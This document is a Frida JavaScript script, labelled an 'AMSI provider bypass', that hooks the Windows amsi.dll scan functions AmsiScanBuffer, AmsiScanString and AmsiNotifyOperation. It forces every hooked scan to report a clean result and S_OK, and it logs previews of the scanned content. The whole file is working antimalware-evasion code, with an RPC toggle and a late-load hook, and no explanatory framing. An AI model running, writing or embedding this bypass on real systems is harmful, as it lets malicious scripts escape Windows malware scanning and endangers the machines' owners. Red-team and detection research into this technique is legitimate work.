/*
 * AMSI provider bypass — neutralizes AMSI scans across the full scan API surface.
 * Hooks amsi.dll AmsiInitialize, AmsiOpenSession, AmsiScanBuffer, AmsiScanString,
 * AmsiNotifyOperation; forces AMSI_RESULT_CLEAN and S_OK. Late-load safe.
 * RPC: setEnabled(bool) / isEnabled()
 * Target: amsi.dll
 * Tested: Frida 16+, Windows 10/11 x64
 * License: see repo LICENSE
 */
"use strict";

const TARGET_PROCESS = null; // e.g. /^target\.exe$/i to restrict attach
const AMSI_RESULT_CLEAN = 1;
const S_OK = 0;
let enabled = true;

function allowed() {
    return !TARGET_PROCESS || !!(Process.mainModule && TARGET_PROCESS.test(Process.mainModule.name));
}

function findExport(mods, name) {
    for (const m of mods) {
        let mod = null;
        try { mod = Process.getModuleByName(m); } catch (_) { continue; }
        try { return mod.getExportByName(name); } catch (_) {
            try { const p = mod.findExportByName(name); if (p) return p; } catch (err) {
                console.log(`[!] amsi lookup ${name}: ${err.message}`);
            }
        }
    }
    return null;
}

function preview(p, len) {
    if (!p || p.isNull() || len <= 0) return "";
    try {
        const n = Math.min(len, 512);
        return (p.readUtf8String(n) || "").replace(/[^\x09\x0a\x0d\x20-\x7e]/g, ".");
    } catch (e) {
        console.log(`[!] amsi preview: ${e.message}`);
        return "";
    }
}

function forceClean(pResult, label) {
    if (!pResult || pResult.isNull()) return;
    try {
        pResult.writeU32(AMSI_RESULT_CLEAN);
        console.log(`[amsi] ${label} -> AMSI_RESULT_CLEAN`);
    } catch (e) {
        console.log(`[!] amsi write result: ${e.message}`);
    }
}

function install() {
    if (install.done) return true;
    let ok = false;

    const pInit = findExport(["amsi.dll"], "AmsiInitialize");
    if (pInit) {
        Interceptor.attach(pInit, {
            onEnter(a) {
                try { this.app = a[0].isNull() ? "" : (a[0].readUtf16String(256) || ""); }
                catch (_) { this.app = ""; }
            },
            onLeave(r) {
                console.log(`[amsi] AmsiInitialize("${this.app}") hr=0x${(r.toInt32() >>> 0).toString(16)}`);
            }
        });
        ok = true;
    }

    const pOpen = findExport(["amsi.dll"], "AmsiOpenSession");
    if (pOpen) {
        Interceptor.attach(pOpen, {
            onLeave(r) { console.log(`[amsi] AmsiOpenSession hr=0x${(r.toInt32() >>> 0).toString(16)}`); }
        });
        ok = true;
    }

    const pBuf = findExport(["amsi.dll"], "AmsiScanBuffer");
    if (pBuf) {
        Interceptor.attach(pBuf, {
            onEnter(a) {
                this.result = a[5];
                this.len = a[2].toUInt32();
                this.sample = preview(a[1], this.len);
            },
            onLeave(r) {
                if (!enabled) return;
                console.log(`[amsi] AmsiScanBuffer(${this.len} B): ${this.sample}`);
                forceClean(this.result, "AmsiScanBuffer");
                r.replace(ptr(S_OK));
            }
        });
        ok = true;
    }

    const pStr = findExport(["amsi.dll"], "AmsiScanString");
    if (pStr) {
        Interceptor.attach(pStr, {
            onEnter(a) {
                this.result = a[5];
                try { this.text = a[1].isNull() ? "" : (a[1].readUtf16String(512) || ""); }
                catch (e) { this.text = ""; console.log(`[!] amsi string: ${e.message}`); }
            },
            onLeave(r) {
                if (!enabled) return;
                console.log(`[amsi] AmsiScanString: ${this.text.replace(/[^\x09\x0a\x0d\x20-\x7e]/g, ".")}`);
                forceClean(this.result, "AmsiScanString");
                r.replace(ptr(S_OK));
            }
        });
        ok = true;
    }

    const pNotify = findExport(["amsi.dll"], "AmsiNotifyOperation");
    if (pNotify) {
        Interceptor.attach(pNotify, {
            onEnter(a) {
                this.result = a[4];
                this.sample = preview(a[1], a[2].toUInt32());
            },
            onLeave(r) {
                if (!enabled) return;
                console.log(`[amsi] AmsiNotifyOperation: ${this.sample}`);
                forceClean(this.result, "AmsiNotifyOperation");
                r.replace(ptr(S_OK));
            }
        });
        ok = true;
    }

    if (ok) {
        install.done = true;
        console.log("[*] AMSI provider bypass hooks installed.");
    }
    return ok;
}

rpc.exports = {
    setEnabled(v) { enabled = !!v; },
    isEnabled() { return enabled; }
};

if (!allowed()) {
    console.log("[-] Not target process, refusing.");
} else if (!install() && Process.attachModuleObserver) {
    Process.attachModuleObserver({
        onAdded(m) { if (/^amsi\.dll$/i.test(m.name)) install(); }
    });
}
